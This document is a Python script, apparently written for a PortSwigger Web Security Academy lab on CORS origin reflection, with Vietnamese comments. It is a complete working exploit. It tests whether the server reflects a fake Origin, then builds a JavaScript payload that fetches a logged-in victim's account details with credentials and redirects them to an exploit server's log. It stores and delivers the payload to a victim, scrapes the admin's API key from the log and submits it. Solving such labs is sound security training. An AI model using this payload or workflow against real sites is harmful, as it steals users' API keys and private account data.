# python cross_origin_resource_sharing_solution_1.py -t https://0a3900ef04bee36080ea7cab00a60057.web-security-academy.net/ -u wiener -p peter -es https://exploit-0a8a00e40466e362804f7be6016800fa.exploit-server.net/ --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import urllib.parse
import time


class CrossOriginResourceSharingExploit:
    def __init__(self, target_url, username, password, exploit_server, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        self.exploit_server = exploit_server.rstrip('/')

        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def extract_csrf_token(self, html_text):
        match = re.findall(r'(?<=name="csrf"\svalue=")[^"]+', html_text)
        return match[0] if match else None

    def login(self, username, password, follow_redirects=False):
        login_url = f"{self.url}/login"
        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)

        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }

        res = self.session.post(login_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /login → {res.status_code}")
        return res

    def my_account(self, follow_redirects=False):
        my_account_url = f"{self.url}/my-account"
        response = self.session.get(url=my_account_url, follow_redirects=follow_redirects)
        return response

    def send_request_get(self, url, headers=None, follow_redirects=False):
        response = self.session.get(url=url, headers=headers, follow_redirects=follow_redirects)
        return response

    def send_request_post(self, url, data=None, headers=None, follow_redirects=False):
        response = self.session.post(url=url, data=data, headers=headers, follow_redirects=follow_redirects)
        return response

    def action_payload_exploit_server(self, formAction, payload=None, follow_redirects=False):
        url = self.exploit_server

        data = {
            "urlIsHttps": "on",
            "responseFile": "/exploit",
            "responseHead": "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8",
            "responseBody": payload,
            "formAction": formAction,
        }

        respone = self.session.post(url=url, data=data, follow_redirects=follow_redirects)
        return respone

    def get_access_log(self):
        """Lấy Access Log từ Exploit Server"""
        # Exploit Server có endpoint /log để xem log
        log_url = f"{self.exploit_server}/log"
        res = self.session.get(log_url, follow_redirects=True)
        return res.text

    def check_solved(self, follow_redirects=True):
        res = self.session.get(f"{self.url}/", follow_redirects=follow_redirects)
        return "Congratulations, you solved the lab!" in res.text


def main():
    parser = argparse.ArgumentParser(description="Lab: CORS vulnerability with basic origin reflection")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("-es", "--exploit-server", required=True, help="Exploit server URL (e.g. http://exploit-xxx.exploit-server.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit_bot = CrossOriginResourceSharingExploit(
        args.target,
        args.username,
        args.password,
        args.exploit_server,
        args.proxy
    )

    # STEP 1: Login 
    print("\n[*] STEP 1: Login")
    res = exploit_bot.login(exploit_bot.username, exploit_bot.password)
    if res.status_code != 302:
        print(f"[-] Login failed: {res.status_code}")
        return

    # STEP 2: Kiểm tra lỗ hổng CORS 
    print("\n[*] STEP 2: Kiểm tra lỗ hổng CORS (phản chiếu Origin)")
    my_account_url = f"{exploit_bot.url}/my-account?id={exploit_bot.username}"
    res_my_account = exploit_bot.send_request_get(my_account_url, follow_redirects=True)
    
    # Gửi request với Origin giả để kiểm tra phản chiếu
    test_origin = "https://attacker.com"
    res_test = exploit_bot.send_request_get(
        f"{exploit_bot.url}/accountDetails",
        headers={"Origin": test_origin},
        follow_redirects=False
    )
    
    acao = res_test.headers.get("Access-Control-Allow-Origin")
    acac = res_test.headers.get("Access-Control-Allow-Credentials")
    
    print(f"[*] Access-Control-Allow-Origin: {acao}")
    print(f"[*] Access-Control-Allow-Credentials: {acac}")
    
    if acao != test_origin:
        print("[-] Server không phản chiếu Origin. Lỗ hổng có thể không tồn tại.")
        return
    
    print("[+] Lỗ hổng CORS tồn tại: Server phản chiếu Origin và cho phép credentials!")

    # STEP 3: Tạo payload độc hại 
    print("\n[*] STEP 3: Tạo payload khai thác")
    
    # Payload JavaScript gửi request đến /accountDetails và exfiltrate dữ liệu
    # Sử dụng template với các biến động
    payload = f'''
    <script>
        fetch('{exploit_bot.url}/accountDetails', {{
            method: 'GET',
            credentials: 'include'
        }})
        .then(response => response.text())
        .then(data => {{
            location = '{exploit_bot.exploit_server}/log?key=' + encodeURIComponent(data);
        }})
        .catch(error => console.error(error));
    </script>
    '''
    
    print(f"[+] Payload:\n{payload}")
    
    # Lưu payload lên Exploit Server
    exploit_bot.action_payload_exploit_server(payload=payload, formAction="STORE", follow_redirects=True)
    print("[+] Payload stored successfully.")

    # STEP 4: Gửi payload đến victim 
    print("\n[*] STEP 4: Gửi payload đến victim (admin)")
    exploit_bot.action_payload_exploit_server(payload=payload, formAction="DELIVER_TO_VICTIM", follow_redirects=True)
    print("[+] Payload delivered to victim.")

    # STEP 5: Chờ victim truy cập và lấy log 
    print("\n[*] STEP 5: Chờ victim truy cập và lấy Access Log...")
    time.sleep(3)  # Đợi victim truy cập
    
    log_text = exploit_bot.get_access_log()
    print(f"[+] Access Log:\n{log_text[:500]}...")  # In một phần log
    
    # Trích xuất API key từ log
    # Log có dạng: GET /log?key=%7B...%22apikey%22%3A%20%22...%22...%7D
    apikey_match = re.search(r'apikey%22%3A%20%22([a-zA-Z0-9]+)%22', log_text)
    if not apikey_match:
        # Thử tìm dạng không encode (nếu có)
        apikey_match = re.search(r'"apikey":\s*"([a-zA-Z0-9]+)"', log_text)
    
    if not apikey_match:
        print("[-] Không tìm thấy API key trong log.")
        print("[*] Có thể victim chưa truy cập hoặc payload thất bại.")
        print("[*] Hãy kiểm tra thủ công tại: {exploit_bot.exploit_server}/log")
        return
    
    apikey = apikey_match.group(1)
    print(f"[+] API key của admin: {apikey}")

    # STEP 6: Submit API key 
    print("\n[*] STEP 6: Submit API key để hoàn thành lab")
    submit_url = f"{exploit_bot.url}/submitSolution"
    data = {"answer": apikey}
    res_submit = exploit_bot.send_request_post(submit_url, data=data, follow_redirects=True)
    
    print(f"[+] Submit response: {res_submit.status_code}")
    if '"correct":true' in res_submit.text:
        print("[+] Solved lab!")
    else:
        print("[-] Failed to solve lab.")


if __name__ == "__main__":
    main()